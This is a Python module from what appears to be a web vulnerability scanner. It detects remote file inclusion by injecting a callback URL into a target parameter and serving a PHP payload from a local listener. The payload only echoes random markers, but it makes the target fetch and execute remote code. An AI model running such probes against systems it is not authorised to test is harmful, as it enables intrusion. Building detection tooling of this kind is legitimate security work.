# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

from lib.techniques.base import BaseTechnique, Finding
from lib.logger import random_string


class RfiTechnique(BaseTechnique):
    """Remote File Inclusion (RFI) detection via OOB callback.

    Starts a local HTTP listener that serves a PHP payload containing
    two markers:

    - **php_marker**: embedded in ``<?php echo "..."; ?>`` — if this
      marker appears in the response but the raw PHP tag does not,
      the code was **executed** → RFI confirmed.
    - **text_marker**: placed as plain text — if this marker appears
      in the response (with the raw PHP tag still present), the content
      was **included but not executed** (file inclusion without code
      execution).
    """

    technique_id = 'RFI'
    technique_name = 'remote file inclusion'

    OOB_TIMEOUT = 5

    def test(self, parts, injection_index, http_method, param_label=None):
        param_name = param_label or f'#{injection_index + 1}*'

        result = self._test_rfi(
            parts, injection_index, http_method, param_name)
        if result == 'Q':
            return 'Q'
        if isinstance(result, Finding):
            return result

        return None

    def _test_rfi(self, parts, idx, http_method, param_name):
        cfg = self.config

        if not hasattr(self, '_rfi_callback_host'):
            from lib.oob_server import resolve_callback_host
            self._rfi_callback_host = resolve_callback_host(
                cfg, self.logger)
        callback_host = self._rfi_callback_host

        if not callback_host:
            return None

        msg = "testing RFI via out-of-band callback"
        if self._should_skip(msg):
            return None
        self.logger.info(msg)

        php_marker = random_string()
        text_marker = random_string()
        oob_marker = random_string()
        php_body = f'{text_marker}<?php echo "{php_marker}"; ?>'

        from lib.oob_server import start_oob_server
        server = start_oob_server(
            cfg, self.logger,
            response_body=php_body, timeout=self.OOB_TIMEOUT)
        if not server:
            return None

        callback_url = (f'http://{callback_host}:{server.port}'
                        f'/bttea_{oob_marker}')

        self.logger.debug(
            f"OOB listener on port {server.port}, "
            f"callback URL: {callback_url}")

        resp, _ = self._inject_payload(callback_url, idx, parts, http_method)
        if resp == 'Q':
            server.stop()
            return 'Q'

        self.logger.info(f"waiting {self.OOB_TIMEOUT}s for RFI callback...")

        hit = server.check(oob_marker)
        server.stop()

        if not hit:
            self.logger.info("no RFI callback received within timeout")
            return None

        body = resp.body if resp and resp != '' else ''
        php_tag = f'<?php echo "{php_marker}"; ?>'

        if php_marker in body and php_tag not in body:
            self.logger.info(
                f"{http_method} parameter '{param_name}' is vulnerable to "
                f"Remote File Inclusion (RFI) — remote PHP code was "
                f"executed!", bold=True)
            return Finding(
                http_method=http_method,
                param_name=param_name,
                technique_type='remote file inclusion',
                payload=callback_url,
                move=0,
            )

        if text_marker in body:
            self.logger.info(
                f"{http_method} parameter '{param_name}' — remote content "
                f"was fetched and included in the response, but not "
                f"executed as PHP code.", bold=True)
            return Finding(
                http_method=http_method,
                param_name=param_name,
                technique_type='remote file inclusion (no exec)',
                payload=callback_url,
                move=0,
            )

        self.logger.info(
            f"{http_method} parameter '{param_name}' — the target server "
            f"fetched our callback URL, but the content was not reflected "
            f"in the response.")
        return Finding(
            http_method=http_method,
            param_name=param_name,
            technique_type='remote file inclusion (fetch only)',
            payload=callback_url,
            move=0,
        )
